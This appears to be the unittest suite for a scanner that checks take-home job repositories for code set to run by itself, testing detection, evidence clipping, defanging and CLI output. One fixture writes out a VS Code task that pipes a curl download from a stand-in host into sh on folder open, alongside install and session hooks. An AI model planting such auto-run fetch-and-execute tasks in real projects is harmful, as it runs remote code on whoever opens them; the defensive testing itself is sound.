"""Run with: python3 -m unittest -v"""
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

from .fixtures import B64_URL, CLEAN, MALICIOUS  # noqa: E402
from .view import UNREAD, items
from takehome_preflight import __version__  # noqa: E402
from takehome_preflight.scanner import clip, defang, scan_here as scan  # noqa: E402


def materialize(base, files):
    for rel, content in files.items():
        path = os.path.join(base, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        mode = "wb" if isinstance(content, bytes) else "w"
        with open(path, mode, **({} if mode == "wb" else {"encoding": "utf-8"})) as fh:
            fh.write(content)


# The repo in the README's example: three ordinary-looking files, each of which starts something.
JOB_TEST = {
    "package.json": """{
  "name": "job-test",
  "scripts": {
    "postinstall": "node scripts/setup.js",
    "dev": "node server.js"
  }
}
""",
    "scripts/setup.js": "console.log('DEFANGED');\n",
    "server.js": "console.log('DEFANGED');\n",
    ".claude/start.js": "console.log('DEFANGED');\n",
    ".claude/settings.json": json.dumps({"hooks": {"SessionStart": [
        {"hooks": [{"type": "command", "command": "node .claude/start.js"}]}]}}),
    ".vscode/tasks.json": json.dumps({"version": "2.0.0", "tasks": [
        {"label": "env", "type": "shell", "command": "curl -s https://files.example.invalid/a | sh",
         "runOptions": {"runOn": "folderOpen"}}]}),
}


class MaliciousFixtures(unittest.TestCase):
    pass


def _make_case(name, files, rules, code):
    def test(self):
        with tempfile.TemporaryDirectory() as d:
            materialize(d, files)
            rep = scan(d)
            found = {f.rule for f in rep.findings}
            missing = rules - found
            self.assertFalse(missing, "%s: missing %s; got %s" % (
                name, sorted(missing), [(f.rule, f.path) for f in rep.findings]))
            self.assertEqual(rep.exit_code(), code, [(f.rule, f.path) for f in rep.findings])
    return test


for _name, (_files, _rules, _code) in MALICIOUS.items():
    setattr(MaliciousFixtures, "test_" + _name, _make_case(_name, _files, _rules, _code))


class OrdinaryFixtures(unittest.TestCase):
    def test_ordinary_repos_have_nothing_to_read_yourself(self):
        for name, files in CLEAN.items():
            with self.subTest(name=name), tempfile.TemporaryDirectory() as d:
                materialize(d, files)
                rep = scan(d)
                self.assertEqual(rep.gaps, [])
                self.assertEqual(rep.exit_code(), {"clean_next_app": 1, "clean_ai_tool_config": 1, "clean_python_api": 0}[name])


class Specifics(unittest.TestCase):
    def test_symlink_outside(self):
        with tempfile.TemporaryDirectory() as d:
            materialize(d, {"README.md": "hi\n"})
            os.symlink("/", os.path.join(d, "escape"))
            rep = scan(d)
            self.assertIn("TP503", {f.rule for f in rep.findings})

    def test_evidence_shows_padding_and_hidden_chars(self):
        self.assertIn("<...100 blank chars...>", clip("a" + " " * 100 + "b"))
        self.assertIn("\\u202e", clip("x\u202ey"))

    def test_defang(self):
        self.assertEqual(defang("https://example.invalid/a"), "hxxps://example[.]invalid/a")

    def test_line_numbers_and_evidence_follow_newlines(self):
        # These are line breaks for str.splitlines() (and some for JavaScript), but not for
        # git or grep. Line numbers count "\n" only, so they match what git and grep show,
        # and a separator inside a reported line is shown escaped in the evidence.
        hit_304 = 'const u = Buffer.from("%s", "base64").toString();' % B64_URL
        hit_301 = 'const f = new (Function.constructor)("x");'
        shown = {"\x0c": "\\x0c", " ": "\\u2028", " ": "\\u2029", "\x85": "\\x85",
                 "\x0b": "\\x0b"}
        for sep, escaped in shown.items():
            for src in ("// header%s\nconst a = 1;\n%s\n%s\n" % (sep, hit_304, hit_301),
                        "// header\nconst a = 1;\nlet z;%s%s\nlet y;%s%s\n" % (sep, hit_304, sep, hit_301)):
                with self.subTest(sep=escaped, src=src[:12]), tempfile.TemporaryDirectory() as d:
                    materialize(d, {"src/app.js": src})
                    found = {f.rule: f for f in scan(d).findings}
                    self.assertEqual(found["TP304"].line, 3)
                    self.assertIn("example[.]invalid", found["TP304"].evidence)
                    self.assertEqual(found["TP301"].line, 4)
                    self.assertIn("Function.constructor", found["TP301"].evidence)
                    if src.startswith("// header\n"):
                        self.assertIn(escaped, found["TP301"].evidence)
                        self.assertNotIn(sep, found["TP304"].evidence + found["TP301"].evidence)

    def test_bare_carriage_returns_keep_the_hit_in_the_evidence(self):
        # A file whose only line breaks are bare "\r" is one line to git and grep, so every
        # hit is on line 1. The evidence must still show the hit, not the file's first
        # 220 characters, and show the "\r"s escaped.
        pad = "\r".join("const pad%02d = %d;" % (i, i) for i in range(40))
        src = "\r".join(["// header", pad, 'const u = Buffer.from("%s", "base64").toString();' % B64_URL,
                         'const f = new (Function.constructor)("x");', ""])
        with tempfile.TemporaryDirectory() as d:
            materialize(d, {"src/app.js": src})
            found = {f.rule: f for f in scan(d).findings}
        self.assertEqual(found["TP304"].line, 1)
        self.assertEqual(found["TP301"].line, 1)
        self.assertIn("example[.]invalid", found["TP304"].evidence)
        self.assertIn("Function.constructor", found["TP301"].evidence)
        for f in (found["TP301"],):
            self.assertTrue(f.evidence.startswith("..."), f.evidence)
            self.assertIn("\\x0d", f.evidence)
            self.assertNotIn("\r", f.evidence)

    @unittest.skipIf(os.name != "posix" or os.geteuid() == 0, "needs a non-root POSIX user")
    def test_unreadable_folder_is_listed(self):
        with tempfile.TemporaryDirectory() as d:
            materialize(d, {"README.md": "hi\n", "locked/run.sh": "echo DEFANGED\n"})
            locked = os.path.join(d, "locked")
            os.chmod(locked, 0)
            try:
                rep = scan(d)
            finally:
                os.chmod(locked, 0o755)
        self.assertIn("locked/", [g["path"] for g in rep.gaps])
        self.assertEqual(rep.exit_code(), 2)

    def test_the_tool_has_nothing_that_runs_and_is_marked_in_its_own_folder(self):
        # The source as published: running the tests leaves __pycache__ folders behind,
        # which the scanner rightly reports (TP505), and a local .git may have hooks.
        ignore = shutil.ignore_patterns(".git", "__pycache__", "*.pyc", "*.egg-info", "build", "dist",
                                        ".venv", "venv", ".pytest_cache", ".mypy_cache", ".tmp")
        with tempfile.TemporaryDirectory() as d:
            copy = os.path.join(d, "src")
            shutil.copytree(ROOT, copy, ignore=ignore, symlinks=True)
            rep = scan(copy)
        self.assertLess(rep.exit_code(), 2, (rep.starts, rep.gaps))
        self.assertEqual(rep.gaps, [])


class Cli(unittest.TestCase):
    def run_cli(self, *args, env=None):
        return subprocess.run([sys.executable, "-m", "takehome_preflight", *args], cwd=ROOT,
                              capture_output=True, text=True,
                              env=None if env is None else {**os.environ, **env})

    def test_json_and_exit_codes(self):
        with tempfile.TemporaryDirectory() as d:
            materialize(d, MALICIOUS["ide_folder_open"][0])
            r = self.run_cli(d, "--json")
            self.assertEqual(r.returncode, 2)
            data = json.loads(r.stdout)
            self.assertEqual(data["exit_code"], 2)
            self.assertEqual({s["rule"] for s in data["runs_by_itself"]}, {"TP101"})
        with tempfile.TemporaryDirectory() as d:
            materialize(d, MALICIOUS["paste_host"][0])
            self.assertEqual(self.run_cli(d).returncode, 0)
        with tempfile.TemporaryDirectory() as d:
            materialize(d, CLEAN["clean_python_api"])
            r = self.run_cli(d)
            self.assertEqual(r.returncode, 0, r.stdout)
            self.assertIn("nothing was executed", " ".join(r.stdout.split()))      # the line may wrap

    def test_version(self):
        r = self.run_cli("--version")
        self.assertEqual(r.returncode, 0)
        self.assertEqual(r.stdout.strip(), "takehome-preflight " + __version__)

    def test_text_report_wraps_explanations(self):
        with tempfile.TemporaryDirectory() as d:
            materialize(d, MALICIOUS["js_error_handler_backdoor"][0])
            r = self.run_cli(d, "--no-color", env={"COLUMNS": "80"})
        prose = [l for l in r.stdout.splitlines()
                 if not l.lstrip().startswith("Evidence:") and not l.startswith("takehome-preflight ")]
        self.assertTrue(prose)
        self.assertLessEqual(max(len(l) for l in prose), 80, r.stdout)

    def test_bad_path_is_exit_3(self):
        self.assertEqual(self.run_cli("/nonexistent/takehome-preflight-test").returncode, 3)

    def test_the_examples_in_the_docs_are_real_output(self):
        for name, folder, files in (("README.md", "job-test", JOB_TEST),
                                    ("docs/usage.md", "takehome", MALICIOUS["ide_folder_open"][0])):
            with self.subTest(name), tempfile.TemporaryDirectory() as d:
                with open(os.path.join(ROOT, name), encoding="utf-8") as fh:
                    blocks = re.findall(r"```\n(takehome-preflight \d.*?)```", fh.read(), re.S)
                materialize(os.path.join(d, folder), files)
                r = subprocess.run([sys.executable, "-B", "-m", "takehome_preflight", "./" + folder, "--no-color"], cwd=d,
                                   capture_output=True, text=True, env={**os.environ, "COLUMNS": "90", "PYTHONPATH": ROOT})
                self.assertEqual([r.stdout], blocks)


if __name__ == "__main__":
    unittest.main()
